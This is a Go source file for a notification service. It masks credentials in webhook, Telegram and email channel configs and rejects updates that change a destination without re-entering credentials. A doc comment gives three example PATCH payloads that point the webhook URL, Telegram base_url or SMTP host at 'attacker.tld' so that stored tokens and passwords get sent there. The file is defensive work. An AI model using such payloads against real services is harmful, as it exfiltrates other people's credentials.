package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix for masked values. When the API echoes
// credentials back, real values are replaced with a value carrying this prefix;
// when the update endpoint receives a value with this prefix, it interprets it
// as "keep the existing value in the database unchanged".
//
// Using a prefix instead of an empty string or a fixed constant lets us attach
// a small identifying hint (see MaskedValue), so users can tell "which bot
// this is" without re-pasting the secret.
const MaskedPrefix = "__masked__"

// MaskedValue generates a masked value:
//
//	"__masked__"              the original value is too short; no hint given
//	"__masked__:…ab12cd"      includes the last 6 chars as an identifying hint
//
// Exposing only the last 6 characters is intentional: the distinguishing part of
// a webhook URL is at the end (such as the WeCom key or Feishu bot ID), while
// the prefix is identical across bots and has no distinguishing value. The last
// 6 characters are insufficient to recover the credential, yet enough for the
// administrator to recognize "that's my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e., echoed by the API
// and left unmodified).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of cfg with the channel's credential fields
// replaced by masked values.
//
// An unknown channel kind returns an empty map instead of the original config --
// better to have the UI show "configuration unavailable" than to echo raw
// content that may contain credentials when the channel kind is unrecognized.
// Non-credential fields are preserved as-is so the UI can display them normally.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested structures like headers are treated as a single credential as a whole:
		// checking sub-keys individually would require each channel to declare another
		// set of rules for "which sub-keys are credentials", adding complexity far
		// outweighing the benefit.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials indicates that "the destination
// changed, but the caller did not take an explicit stance on the credential
// fields". Returned instead of silently allowing or silently dropping
// credentials; see PrepareConfigUpdate for rationale.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // Destination keys that changed
	Missing []string // Credential keys without an explicit stance
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "Destination (" + strings.Join(e.Changed, ", ") + ") changed; please also re-enter credential fields (" +
		strings.Join(e.Missing, ", ") + "): provide new values, or leave them explicitly empty if credentials are no longer needed. " +
		"Existing credentials are only valid for the old destination; reusing them would send them to the new destination."
}

// PrepareConfigUpdate merges channel config and handles the security-sensitive
// case of "destination changed".
//
// It replaces raw MergeConfig on the channel update path to close a proven
// attack vector: destination (where messages are sent) and credentials (what
// identity is used to send them) are two separate sets of fields, and
// MergeConfig keeps stored values for any "unmentioned keys". Thus anyone able
// to PATCH a channel could **change only the destination while omitting
// credentials**, causing the server to send stored real credentials to an
// attacker-controlled endpoint:
//
//	webhook  {config:{url:"https://attacker.tld"}}       -> original Authorization header sent with request
//	telegram {config:{base_url:"https://attacker.tld"}}  -> /bot<real_token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}         -> username and password handed over after STARTTLS
//
// This path is completely silent, does not rely on redirects (so blocking
// cross-host redirects cannot stop it), and directly defeats the masking
// mechanism's goal of "never echoing credentials to the browser".
//
// Rule: whenever any destination key is changed to a new value, the caller must
// explicitly take a stance on **every** credential key:
//   - Provide a new value -> use the new value
//   - Explicitly pass an empty string -> credential is no longer needed (preserves clear semantics)
//   - Echo back a masked value / omit the key altogether -> reject
//
// The third case is also rejected because a "masked value" means "keep the old
// credential", and the old credential is only valid for the old destination.
// We intentionally do not "auto-drop credentials" -- for optional credential
// fields (webhook headers, email password), that would silently turn into
// "auth disappeared yet the endpoint returned 200", which is harder to diagnose
// than an error. Better to make the operator enter it once more.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("channel kind %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// If a non-string credential value (e.g. webhook headers, which is an object)
	// embeds a masked literal, the caller stuffed the "keep original" sentinel
	// inside the struct. MergeConfig only recognizes "a string with the prefix"
	// as masked, so this shape would be persisted verbatim as a regular object --
	// leaving literal "__masked__" in the database and causing auth to silently
	// fail with no error. Better to reject it.
	//
	// This check MUST come **first**: when the destination hasn't changed, the
	// function returns early, so putting it later would only cover the
	// "destination changed" path (the first version got this wrong and tests
	// caught it).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find destination keys that actually changed. Masked values count as "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Destination unchanged; use normal merge (masked keeps stored, empty clears, rest overwrite).
		return MergeConfig(stored, incoming), nil
	}

	// Destination changed: require an explicit stance for every credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects submitting the masked sentinel nested inside
// a non-string structure.
//
// The masking mechanism assumes "the entire value is a string". Object fields
// like webhook headers can only be masked as a whole (written as the string
// "__masked__") or submitted as a whole; stuffing the sentinel inside an object
// neither expresses "keep unchanged" nor avoids being stored as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("field %s contains masked marker %q: this field can only be kept as a whole by leaving it masked or replaced as a whole, not by embedding a masked placeholder inside a structured value",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares two config values for equivalence. Marshaling to
// JSON handles type differences along the way -- a port submitted by the
// frontend is a JSON number, while reading from DB yields float64, so direct ==
// would produce false negatives.
//
// "Blank" values must be normalized before comparison: an empty string and a
// "missing key" represent the same state in this config model because
// MergeConfig treats an empty string as an explicit clear and deletes the key.
// Without normalization, an optional destination field left blank (Telegram's
// base_url is the only such field: blank means use the official endpoint) would
// hit this path:
//
//	created with base_url:""  ->  first save deletes the key via MergeConfig
//	-> second save sends incoming "" while stored lacks the key, flagged as "destination changed"
//	-> credential is masked -> 400 "Destination changed; please also re-enter credential fields"
//
// Every subsequent save would fail unless the user re-pasted the Bot Token,
// even though they changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue determines whether a config value is "blank".
// Criteria must match MergeConfig's clear check (strings.TrimSpace(s) == "");
// otherwise a gap opens where "MergeConfig thinks it should be deleted, while
// sameConfigValue thinks it has a value".
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored when updating channel config.
//
// Rules:
//   - Key in incoming with a masked value -> keep stored value (user didn't change this field)
//   - Key in incoming with an empty string -> treat as explicit clear, delete key
//   - Remaining keys -> overwrite with incoming value
//   - Key in stored absent from incoming -> keep (partial update semantics)
//
// Whether an empty string means "clear" must be explicit: frontend forms submit
// unfilled fields as empty strings; treating that as a valid value would wipe
// fields "left blank to keep original". Here we choose explicit clear because
// users otherwise have no way to clear a misconfigured field (omitting keys
// could distinguish "not provided" from "empty", but the UI doesn't need that
// distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // Masked value = unmodified, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
